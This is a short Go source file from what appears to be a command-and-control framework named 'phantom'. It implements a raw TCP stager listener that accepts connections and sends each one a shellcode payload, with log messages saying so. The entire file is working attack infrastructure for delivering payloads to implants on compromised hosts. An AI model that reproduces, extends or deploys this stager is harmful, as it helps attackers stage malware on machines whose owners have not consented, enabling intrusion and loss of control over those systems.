package c2


import (
	"fmt"
	"net"

	"github.com/cryptdefender3232/phantom/server/log"
)

var (
	tcpLog = log.NamedLogger("c2", "tcp-stager")
)

func StartTCPListener(bindIface string, port uint16, data []byte) (net.Listener, error) {
	tcpLog.Infof("Starting Raw TCP listener on %s:%d", bindIface, port)
	ln, err := net.Listen("tcp", fmt.Sprintf("%s:%d", bindIface, port))
	if err != nil {
		mtlsLog.Error(err)
		return nil, err
	}
	go acceptConnections(ln, data)
	return ln, nil
}

func acceptConnections(ln net.Listener, data []byte) {
	for {
		conn, err := ln.Accept()
		if err != nil {
			if errType, ok := err.(*net.OpError); ok && errType.Op == "accept" {
				break
			}
			tcpLog.Errorf("Accept failed: %v", err)
			continue
		}
		go handleConnection(conn, data)
	}
}

func handleConnection(conn net.Conn, data []byte) {
	mtlsLog.Infof("Accepted incoming connection: %s", conn.RemoteAddr())
	tcpLog.Infof("Sending shellcode (%d)\n", len(data))
	conn.Write(data)
	conn.Close()
}
